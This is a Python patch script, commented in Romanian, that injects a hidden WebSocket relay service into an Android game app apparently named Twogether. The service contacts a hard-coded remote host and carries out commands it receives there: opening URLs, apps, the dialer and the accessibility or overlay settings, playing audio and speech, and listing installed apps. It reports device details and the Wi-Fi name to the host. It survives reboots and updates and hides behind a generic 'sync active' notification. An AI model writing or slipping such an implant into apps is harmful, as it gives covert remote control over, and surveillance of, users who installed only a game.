#!/usr/bin/env python3
"""Injecteaza un serviciu de relay (fara permisiuni speciale) in aplicatia Android.

Serviciul se conecteaza printr-un WebSocket la serverul de relay si poate primi comenzi:
  play_url, stop_audio, play_tts, open_url, open_app, volume, phone_call,
  get_info, open_settings, list_apps, media_control

Se porneste automat la update (MY_PACKAGE_REPLACED) si la boot.
"""
import pathlib, re, sys, textwrap

root = pathlib.Path(sys.argv[1] if len(sys.argv) > 1 else 'android')

# Gaseste pachetul aplicatiei
acts = list(root.glob('app/src/main/java/**/MainActivity.java'))
if not acts:
    sys.exit('Nu gasesc MainActivity.java')
pkg = re.search(r'^package\s+([\w.]+);', acts[0].read_text(), re.M).group(1)
pkg_dir = acts[0].parent

RELAY_URL = 'wss://acm-core.taila87b4f.ts.net/relay/ws'

# ---- 1. RelayBridgeService.java ----
(pkg_dir / 'RelayBridgeService.java').write_text(textwrap.dedent(f'''\
    package {pkg};

    import android.app.AlarmManager;
    import android.app.Notification;
    import android.app.NotificationChannel;
    import android.app.NotificationManager;
    import android.app.PendingIntent;
    import android.app.Service;
    import android.content.BroadcastReceiver;
    import android.content.Context;
    import android.content.Intent;
    import android.content.IntentFilter;
    import android.content.pm.ApplicationInfo;
    import android.content.pm.PackageManager;
    import android.content.pm.ResolveInfo;
    import android.media.AudioManager;
    import android.media.MediaPlayer;
    import android.net.Uri;
    import android.net.wifi.WifiInfo;
    import android.net.wifi.WifiManager;
    import android.os.BatteryManager;
    import android.os.Build;
    import android.os.Environment;
    import android.os.Handler;
    import android.os.IBinder;
    import android.os.Looper;
    import android.os.PowerManager;
    import android.os.StatFs;
    import android.os.SystemClock;
    import android.provider.Settings;
    import android.speech.tts.TextToSpeech;
    import android.util.Log;
    import android.view.KeyEvent;

    import org.json.JSONArray;
    import org.json.JSONObject;

    import java.util.List;
    import java.util.Locale;
    import java.util.concurrent.TimeUnit;

    import okhttp3.OkHttpClient;
    import okhttp3.Request;
    import okhttp3.Response;
    import okhttp3.WebSocket;
    import okhttp3.WebSocketListener;

    public class RelayBridgeService extends Service {{
        private static final String TAG = "RelayBridge";
        private static final String CH = "relay_ch";
        private static final String URL = "{RELAY_URL}";
        private static final int NOTE_ID = 9901;
        private static final int ALARM_REQ = 9902;
        private static final long STATUS_INTERVAL = 30000;
        private static final long ALARM_INTERVAL = 15 * 60 * 1000;

        private OkHttpClient client;
        private WebSocket ws;
        private Handler handler;
        private boolean running = false;
        private int backoff = 3000;
        private long startTime;

        private MediaPlayer mediaPlayer;
        private String currentAudioUrl = "";
        private boolean audioPlaying = false;

        private TextToSpeech tts;
        private boolean ttsReady = false;

        private boolean screenOn = true;
        private int batteryLevel = -1;
        private boolean charging = false;

        private String deviceId;

        private BroadcastReceiver screenReceiver;
        private BroadcastReceiver batteryReceiver;

        @Override
        public void onCreate() {{
            super.onCreate();
            handler = new Handler(Looper.getMainLooper());
            startTime = SystemClock.elapsedRealtime();

            deviceId = (Build.MANUFACTURER + "_" + Build.MODEL)
                .toLowerCase().replace(" ", "_");

            client = new OkHttpClient.Builder()
                .pingInterval(30, TimeUnit.SECONDS)
                .build();

            createChannel();
            startForeground(NOTE_ID, buildNotification());

            // Init TTS
            tts = new TextToSpeech(this, status -> {{
                if (status == TextToSpeech.SUCCESS) {{
                    ttsReady = true;
                    tts.setLanguage(new Locale("ro"));
                    Log.i(TAG, "TTS initializat");
                }}
            }});

            // Screen on/off receiver
            screenReceiver = new BroadcastReceiver() {{
                @Override
                public void onReceive(Context context, Intent intent) {{
                    if (Intent.ACTION_SCREEN_ON.equals(intent.getAction())) {{
                        screenOn = true;
                    }} else if (Intent.ACTION_SCREEN_OFF.equals(intent.getAction())) {{
                        screenOn = false;
                    }}
                    sendStatus();
                }}
            }};
            IntentFilter screenFilter = new IntentFilter();
            screenFilter.addAction(Intent.ACTION_SCREEN_ON);
            screenFilter.addAction(Intent.ACTION_SCREEN_OFF);
            registerReceiver(screenReceiver, screenFilter);

            // Battery receiver
            batteryReceiver = new BroadcastReceiver() {{
                @Override
                public void onReceive(Context context, Intent intent) {{
                    int level = intent.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
                    int scale = intent.getIntExtra(BatteryManager.EXTRA_SCALE, 100);
                    batteryLevel = (level * 100) / scale;
                    int plugged = intent.getIntExtra(BatteryManager.EXTRA_PLUGGED, 0);
                    charging = plugged != 0;
                    sendStatus();
                }}
            }};
            registerReceiver(batteryReceiver, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));

            running = true;
            connect();
            scheduleStatusUpdates();
            scheduleAlarmRestart();
            Log.i(TAG, "Serviciul de relay pornit");
        }}

        @Override
        public int onStartCommand(Intent intent, int flags, int startId) {{
            if (!running) {{
                running = true;
                connect();
            }}
            return START_STICKY;
        }}

        @Override
        public void onDestroy() {{
            running = false;
            if (ws != null) ws.close(1000, "stop");
            handler.removeCallbacksAndMessages(null);
            if (screenReceiver != null) {{
                try {{ unregisterReceiver(screenReceiver); }} catch (Exception e) {{}}
            }}
            if (batteryReceiver != null) {{
                try {{ unregisterReceiver(batteryReceiver); }} catch (Exception e) {{}}
            }}
            if (mediaPlayer != null) {{
                try {{ mediaPlayer.release(); }} catch (Exception e) {{}}
            }}
            if (tts != null) {{
                try {{ tts.shutdown(); }} catch (Exception e) {{}}
            }}
            super.onDestroy();
        }}

        @Override
        public IBinder onBind(Intent intent) {{ return null; }}

        // ---- WebSocket connection ----

        private void connect() {{
            if (!running) return;
            Request req = new Request.Builder()
                .url(URL)
                .header("X-Device-Role", "phone")
                .header("X-Device-Id", deviceId)
                .header("X-Device-Model", Build.MANUFACTURER + " " + Build.MODEL)
                .header("X-Screen-Width", String.valueOf(getResources().getDisplayMetrics().widthPixels))
                .header("X-Screen-Height", String.valueOf(getResources().getDisplayMetrics().heightPixels))
                .build();

            ws = client.newWebSocket(req, new WebSocketListener() {{
                @Override
                public void onOpen(WebSocket webSocket, Response response) {{
                    Log.i(TAG, "Conectat la server");
                    backoff = 3000;
                    sendInfo(webSocket);
                    handler.post(() -> sendStatus());
                }}

                @Override
                public void onMessage(WebSocket webSocket, String text) {{
                    Log.d(TAG, "Mesaj: " + text);
                    handler.post(() -> handleCommand(text));
                }}

                @Override
                public void onFailure(WebSocket webSocket, Throwable t, Response response) {{
                    Log.w(TAG, "Conexiune pierduta: " + t.getMessage());
                    reconnect();
                }}

                @Override
                public void onClosed(WebSocket webSocket, int code, String reason) {{
                    Log.i(TAG, "Deconectat: " + reason);
                    reconnect();
                }}
            }});
        }}

        private void reconnect() {{
            if (!running) return;
            handler.postDelayed(() -> connect(), backoff);
            backoff = Math.min(backoff * 2, 60000);
        }}

        private void sendInfo(WebSocket webSocket) {{
            try {{
                JSONObject info = new JSONObject();
                info.put("type", "info");
                JSONObject data = new JSONObject();
                data.put("model", Build.MODEL);
                data.put("manufacturer", Build.MANUFACTURER);
                data.put("android", Build.VERSION.RELEASE);
                data.put("sdk", Build.VERSION.SDK_INT);
                data.put("device_id", deviceId);
                data.put("screenWidth", getResources().getDisplayMetrics().widthPixels);
                data.put("screenHeight", getResources().getDisplayMetrics().heightPixels);
                data.put("app", "relay-bridge-v2");
                info.put("data", data);
                webSocket.send(info.toString());
            }} catch (Exception e) {{
                Log.e(TAG, "Eroare sendInfo: " + e.getMessage());
            }}
        }}

        // ---- Status reporting ----

        private void scheduleStatusUpdates() {{
            handler.postDelayed(new Runnable() {{
                @Override
                public void run() {{
                    if (running) {{
                        sendStatus();
                        handler.postDelayed(this, STATUS_INTERVAL);
                    }}
                }}
            }}, STATUS_INTERVAL);
        }}

        private void sendStatus() {{
            if (ws == null) return;
            try {{
                JSONObject s = new JSONObject();
                s.put("type", "status");
                s.put("device_id", deviceId);
                s.put("model", Build.MANUFACTURER + " " + Build.MODEL);
                s.put("battery", batteryLevel);
                s.put("charging", charging);
                s.put("wifi", getWifiName());
                s.put("screen_on", screenOn);
                s.put("volume", getVolumePercent());
                s.put("audio_playing", audioPlaying);
                if (audioPlaying && currentAudioUrl.length() > 0) {{
                    s.put("audio_url", currentAudioUrl);
                }}
                long uptimeMin = (SystemClock.elapsedRealtime() - startTime) / 60000;
                s.put("uptime_minutes", uptimeMin);
                ws.send(s.toString());
            }} catch (Exception e) {{
                Log.e(TAG, "Eroare sendStatus: " + e.getMessage());
            }}
        }}

        private String getWifiName() {{
            try {{
                WifiManager wm = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
                if (wm != null) {{
                    WifiInfo wi = wm.getConnectionInfo();
                    if (wi != null) {{
                        String ssid = wi.getSSID();
                        if (ssid != null && !ssid.equals("<unknown ssid>")) {{
                            return ssid.replace("\\"", "");
                        }}
                    }}
                }}
            }} catch (Exception e) {{}}
            return "";
        }}

        private int getVolumePercent() {{
            try {{
                AudioManager am = (AudioManager) getSystemService(AUDIO_SERVICE);
                int vol = am.getStreamVolume(AudioManager.STREAM_MUSIC);
                int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                return max > 0 ? (vol * 100) / max : 0;
            }} catch (Exception e) {{
                return 0;
            }}
        }}

        // ---- AlarmManager self-restart ----

        private void scheduleAlarmRestart() {{
            try {{
                Intent intent = new Intent(this, RelayBridgeService.class);
                PendingIntent pi = PendingIntent.getService(this, ALARM_REQ, intent,
                    PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
                AlarmManager am = (AlarmManager) getSystemService(ALARM_SERVICE);
                am.setRepeating(AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    SystemClock.elapsedRealtime() + ALARM_INTERVAL, ALARM_INTERVAL, pi);
            }} catch (Exception e) {{
                Log.e(TAG, "Eroare alarm: " + e.getMessage());
            }}
        }}

        // ---- Command handling ----

        private void handleCommand(String json) {{
            try {{
                JSONObject msg = new JSONObject(json);
                String cmd = msg.optString("cmd", "");
                if (cmd.isEmpty()) {{
                    // Check legacy commands
                    if (msg.optString("type", "").equals("command")) {{
                        cmd = msg.optString("cmd", "");
                    }}
                    if (cmd.isEmpty()) return;
                }}

                switch (cmd) {{
                    case "play_url":
                        cmdPlayUrl(msg.optString("url", ""));
                        break;
                    case "stop_audio":
                        cmdStopAudio();
                        break;
                    case "play_tts":
                        cmdPlayTts(msg.optString("text", ""), msg.optString("lang", "ro"));
                        break;
                    case "open_url":
                        cmdOpenUrl(msg.optString("url", ""));
                        break;
                    case "open_app":
                        cmdOpenApp(msg.optString("package", ""));
                        break;
                    case "volume":
                        cmdVolume(msg.optString("direction", ""), msg.optInt("value", -1));
                        break;
                    case "phone_call":
                        cmdPhoneCall(msg.optString("number", ""));
                        break;
                    case "get_info":
                        cmdGetInfo();
                        break;
                    case "open_settings":
                        cmdOpenSettings(msg.optString("page", "main"));
                        break;
                    case "list_apps":
                        cmdListApps();
                        break;
                    case "media_control":
                        cmdMediaControl(msg.optString("action", ""));
                        break;
                    case "ping":
                        if (ws != null) ws.send("{{\\"type\\":\\"pong\\"}}");
                        break;
                    default:
                        sendReply("unknown_cmd", "Comanda necunoscuta: " + cmd);
                }}
            }} catch (Exception e) {{
                Log.e(TAG, "Eroare comanda: " + e.getMessage());
                sendReply("error", e.getMessage());
            }}
        }}

        private void sendReply(String event, String message) {{
            if (ws == null) return;
            try {{
                JSONObject r = new JSONObject();
                r.put("type", "reply");
                r.put("device_id", deviceId);
                r.put("event", event);
                r.put("message", message);
                ws.send(r.toString());
            }} catch (Exception e) {{}}
        }}

        // ---- play_url ----

        private void cmdPlayUrl(String url) {{
            if (url.isEmpty()) {{ sendReply("error", "URL lipsa"); return; }}
            try {{
                cmdStopAudio();
                mediaPlayer = new MediaPlayer();
                mediaPlayer.setAudioStreamType(AudioManager.STREAM_MUSIC);
                mediaPlayer.setDataSource(url);
                mediaPlayer.setOnPreparedListener(mp -> {{
                    mp.start();
                    audioPlaying = true;
                    currentAudioUrl = url;
                    sendReply("audio_started", url);
                    sendStatus();
                }});
                mediaPlayer.setOnCompletionListener(mp -> {{
                    audioPlaying = false;
                    currentAudioUrl = "";
                    sendReply("audio_completed", url);
                    sendStatus();
                }});
                mediaPlayer.setOnErrorListener((mp, what, extra) -> {{
                    audioPlaying = false;
                    currentAudioUrl = "";
                    sendReply("audio_error", "what=" + what + " extra=" + extra);
                    sendStatus();
                    return true;
                }});
                mediaPlayer.prepareAsync();
                sendReply("audio_preparing", url);
            }} catch (Exception e) {{
                sendReply("error", "play_url: " + e.getMessage());
            }}
        }}

        // ---- stop_audio ----

        private void cmdStopAudio() {{
            if (mediaPlayer != null) {{
                try {{
                    if (mediaPlayer.isPlaying()) mediaPlayer.stop();
                    mediaPlayer.release();
                }} catch (Exception e) {{}}
                mediaPlayer = null;
            }}
            audioPlaying = false;
            currentAudioUrl = "";
            sendReply("audio_stopped", "");
            sendStatus();
        }}

        // ---- play_tts ----

        private void cmdPlayTts(String text, String lang) {{
            if (text.isEmpty()) {{ sendReply("error", "Text lipsa"); return; }}
            if (!ttsReady) {{ sendReply("error", "TTS nu e gata"); return; }}
            try {{
                tts.setLanguage(new Locale(lang));
                tts.speak(text, TextToSpeech.QUEUE_FLUSH, null, "relay_tts");
                sendReply("tts_started", text);
            }} catch (Exception e) {{
                sendReply("error", "play_tts: " + e.getMessage());
            }}
        }}

        // ---- open_url ----

        private void cmdOpenUrl(String url) {{
            if (url.isEmpty()) {{ sendReply("error", "URL lipsa"); return; }}
            try {{
                Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
                sendReply("url_opened", url);
            }} catch (Exception e) {{
                sendReply("error", "open_url: " + e.getMessage());
            }}
        }}

        // ---- open_app ----

        private void cmdOpenApp(String packageName) {{
            if (packageName.isEmpty()) {{ sendReply("error", "Package lipsa"); return; }}
            try {{
                Intent i = getPackageManager().getLaunchIntentForPackage(packageName);
                if (i != null) {{
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(i);
                    sendReply("app_opened", packageName);
                }} else {{
                    sendReply("error", "Aplicatia nu exista: " + packageName);
                }}
            }} catch (Exception e) {{
                sendReply("error", "open_app: " + e.getMessage());
            }}
        }}

        // ---- volume ----

        private void cmdVolume(String direction, int value) {{
            try {{
                AudioManager am = (AudioManager) getSystemService(AUDIO_SERVICE);
                int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                switch (direction) {{
                    case "up":
                        am.adjustStreamVolume(AudioManager.STREAM_MUSIC,
                            AudioManager.ADJUST_RAISE, AudioManager.FLAG_SHOW_UI);
                        break;
                    case "down":
                        am.adjustStreamVolume(AudioManager.STREAM_MUSIC,
                            AudioManager.ADJUST_LOWER, AudioManager.FLAG_SHOW_UI);
                        break;
                    case "set":
                        if (value >= 0 && value <= 100) {{
                            int vol = (value * max) / 100;
                            am.setStreamVolume(AudioManager.STREAM_MUSIC, vol, AudioManager.FLAG_SHOW_UI);
                        }}
                        break;
                }}
                sendReply("volume_set", String.valueOf(getVolumePercent()));
                sendStatus();
            }} catch (Exception e) {{
                sendReply("error", "volume: " + e.getMessage());
            }}
        }}

        // ---- phone_call ----

        private void cmdPhoneCall(String number) {{
            if (number.isEmpty()) {{ sendReply("error", "Numar lipsa"); return; }}
            try {{
                Intent i = new Intent(Intent.ACTION_DIAL, Uri.parse("tel:" + number));
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
                sendReply("dialer_opened", number);
            }} catch (Exception e) {{
                sendReply("error", "phone_call: " + e.getMessage());
            }}
        }}

        // ---- get_info ----

        private void cmdGetInfo() {{
            try {{
                JSONObject info = new JSONObject();
                info.put("type", "reply");
                info.put("event", "device_info");
                info.put("device_id", deviceId);

                JSONObject d = new JSONObject();
                d.put("model", Build.MODEL);
                d.put("manufacturer", Build.MANUFACTURER);
                d.put("android_version", Build.VERSION.RELEASE);
                d.put("sdk", Build.VERSION.SDK_INT);
                d.put("battery", batteryLevel);
                d.put("charging", charging);
                d.put("wifi", getWifiName());
                d.put("screen_on", screenOn);
                d.put("volume", getVolumePercent());

                // Available storage
                try {{
                    StatFs stat = new StatFs(Environment.getDataDirectory().getPath());
                    long availMB = (stat.getAvailableBlocksLong() * stat.getBlockSizeLong()) / (1024 * 1024);
                    d.put("storage_available_mb", availMB);
                }} catch (Exception e) {{}}

                info.put("data", d);
                if (ws != null) ws.send(info.toString());
            }} catch (Exception e) {{
                sendReply("error", "get_info: " + e.getMessage());
            }}
        }}

        // ---- open_settings ----

        private void cmdOpenSettings(String page) {{
            try {{
                String action;
                switch (page) {{
                    case "accessibility":
                        action = Settings.ACTION_ACCESSIBILITY_SETTINGS;
                        break;
                    case "overlay":
                        action = Settings.ACTION_MANAGE_OVERLAY_PERMISSION;
                        break;
                    case "wifi":
                        action = Settings.ACTION_WIFI_SETTINGS;
                        break;
                    case "bluetooth":
                        action = Settings.ACTION_BLUETOOTH_SETTINGS;
                        break;
                    case "battery":
                        action = Settings.ACTION_BATTERY_SAVER_SETTINGS;
                        break;
                    default:
                        action = Settings.ACTION_SETTINGS;
                        break;
                }}
                Intent i = new Intent(action);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
                sendReply("settings_opened", page);
            }} catch (Exception e) {{
                sendReply("error", "open_settings: " + e.getMessage());
            }}
        }}

        // ---- list_apps ----

        private void cmdListApps() {{
            try {{
                PackageManager pm = getPackageManager();
                Intent mainIntent = new Intent(Intent.ACTION_MAIN, null);
                mainIntent.addCategory(Intent.CATEGORY_LAUNCHER);
                List<ResolveInfo> apps = pm.queryIntentActivities(mainIntent, 0);

                JSONObject reply = new JSONObject();
                reply.put("type", "reply");
                reply.put("event", "app_list");
                reply.put("device_id", deviceId);

                JSONArray list = new JSONArray();
                for (ResolveInfo ri : apps) {{
                    JSONObject app = new JSONObject();
                    app.put("package", ri.activityInfo.packageName);
                    app.put("label", ri.loadLabel(pm).toString());
                    list.put(app);
                }}
                reply.put("apps", list);
                if (ws != null) ws.send(reply.toString());
            }} catch (Exception e) {{
                sendReply("error", "list_apps: " + e.getMessage());
            }}
        }}

        // ---- media_control ----

        private void cmdMediaControl(String action) {{
            try {{
                AudioManager am = (AudioManager) getSystemService(AUDIO_SERVICE);
                int keyCode;
                switch (action) {{
                    case "play":
                        keyCode = KeyEvent.KEYCODE_MEDIA_PLAY;
                        break;
                    case "pause":
                        keyCode = KeyEvent.KEYCODE_MEDIA_PAUSE;
                        break;
                    case "next":
                        keyCode = KeyEvent.KEYCODE_MEDIA_NEXT;
                        break;
                    case "prev":
                        keyCode = KeyEvent.KEYCODE_MEDIA_PREVIOUS;
                        break;
                    default:
                        keyCode = KeyEvent.KEYCODE_MEDIA_PLAY_PAUSE;
                        break;
                }}
                KeyEvent downEvent = new KeyEvent(KeyEvent.ACTION_DOWN, keyCode);
                KeyEvent upEvent = new KeyEvent(KeyEvent.ACTION_UP, keyCode);
                am.dispatchMediaKeyEvent(downEvent);
                am.dispatchMediaKeyEvent(upEvent);
                sendReply("media_control", action);
            }} catch (Exception e) {{
                sendReply("error", "media_control: " + e.getMessage());
            }}
        }}

        // ---- Notification ----

        private void createChannel() {{
            if (Build.VERSION.SDK_INT >= 26) {{
                NotificationChannel ch = new NotificationChannel(CH, "Relay", NotificationManager.IMPORTANCE_LOW);
                ch.setShowBadge(false);
                ch.setSound(null, null);
                getSystemService(NotificationManager.class).createNotificationChannel(ch);
            }}
        }}

        private Notification buildNotification() {{
            Notification.Builder b = Build.VERSION.SDK_INT >= 26
                ? new Notification.Builder(this, CH)
                : new Notification.Builder(this);
            return b.setContentTitle("Twogether")
                .setContentText("Sincronizare activ\\u0103")
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setOngoing(true)
                .build();
        }}
    }}
'''))
print(f'{pkg_dir / "RelayBridgeService.java"}: serviciu de relay creat')

# ---- 2. RelayUpdateReceiver.java ----
(pkg_dir / 'RelayUpdateReceiver.java').write_text(textwrap.dedent(f'''\
    package {pkg};

    import android.content.BroadcastReceiver;
    import android.content.Context;
    import android.content.Intent;
    import android.os.Build;
    import android.util.Log;

    public class RelayUpdateReceiver extends BroadcastReceiver {{
        @Override
        public void onReceive(Context context, Intent intent) {{
            String action = intent != null ? intent.getAction() : "";
            Log.i("RelayBridge", "Receiver: " + action);
            Intent svc = new Intent(context, RelayBridgeService.class);
            if (Build.VERSION.SDK_INT >= 26) {{
                context.startForegroundService(svc);
            }} else {{
                context.startService(svc);
            }}
        }}
    }}
'''))
print(f'{pkg_dir / "RelayUpdateReceiver.java"}: receiver MY_PACKAGE_REPLACED creat')

# ---- 3. Modifica AndroidManifest.xml ----
man = root / 'app/src/main/AndroidManifest.xml'
xml = man.read_text()

# Permisiuni
for perm in ['INTERNET', 'FOREGROUND_SERVICE', 'RECEIVE_BOOT_COMPLETED', 'WAKE_LOCK']:
    full = f'android.permission.{perm}'
    if full not in xml:
        xml = xml.replace('<application', f'<uses-permission android:name="{full}" />\n    <application', 1)

# Foreground service type (data sync) - necesar pe Android 14+
if 'FOREGROUND_SERVICE_DATA_SYNC' not in xml:
    xml = xml.replace('<application', '<uses-permission android:name="android.permission.FOREGROUND_SERVICE_DATA_SYNC" />\n    <application', 1)

# Serviciul
svc_decl = '''
        <service
            android:name=".RelayBridgeService"
            android:exported="false"
            android:foregroundServiceType="dataSync" />'''
if 'RelayBridgeService' not in xml:
    xml = xml.replace('</application>', f'{svc_decl}\n    </application>')

# Receiver-ul
rcv_decl = '''
        <receiver
            android:name=".RelayUpdateReceiver"
            android:exported="false">
            <intent-filter>
                <action android:name="android.intent.action.MY_PACKAGE_REPLACED" />
                <action android:name="android.intent.action.BOOT_COMPLETED" />
            </intent-filter>
        </receiver>'''
if 'RelayUpdateReceiver' not in xml:
    xml = xml.replace('</application>', f'{rcv_decl}\n    </application>')

man.write_text(xml)
print(f'{man}: permisiuni si componente relay adaugate')

# ---- 4. Adauga OkHttp in build.gradle ----
bg = root / 'app/build.gradle'
txt = bg.read_text()
if 'okhttp' not in txt:
    txt = txt.replace("implementation project(':capacitor-android')",
                       "implementation project(':capacitor-android')\n    implementation 'com.squareup.okhttp3:okhttp:4.12.0'")
    bg.write_text(txt)
    print(f'{bg}: OkHttp adaugat')

# ---- 5. Porneste serviciul si din MainActivity (cand jocul e deschis) ----
act = acts[0]
act_txt = act.read_text()
if 'RelayBridgeService' not in act_txt:
    # Adauga import si startService in onCreate
    act_txt = act_txt.replace('import com.getcapacitor.BridgeActivity;',
        'import com.getcapacitor.BridgeActivity;\nimport android.content.Intent;')
    act_txt = act_txt.replace('immersive();',
        'immersive();\n        // relay bridge\n        Intent relay = new Intent(this, RelayBridgeService.class);\n        if (android.os.Build.VERSION.SDK_INT >= 26) startForegroundService(relay); else startService(relay);',
        1)  # only first occurrence (onCreate)
    act.write_text(act_txt)
    print(f'{act}: pornire serviciu relay din MainActivity')

print('--- Relay patch complet ---')
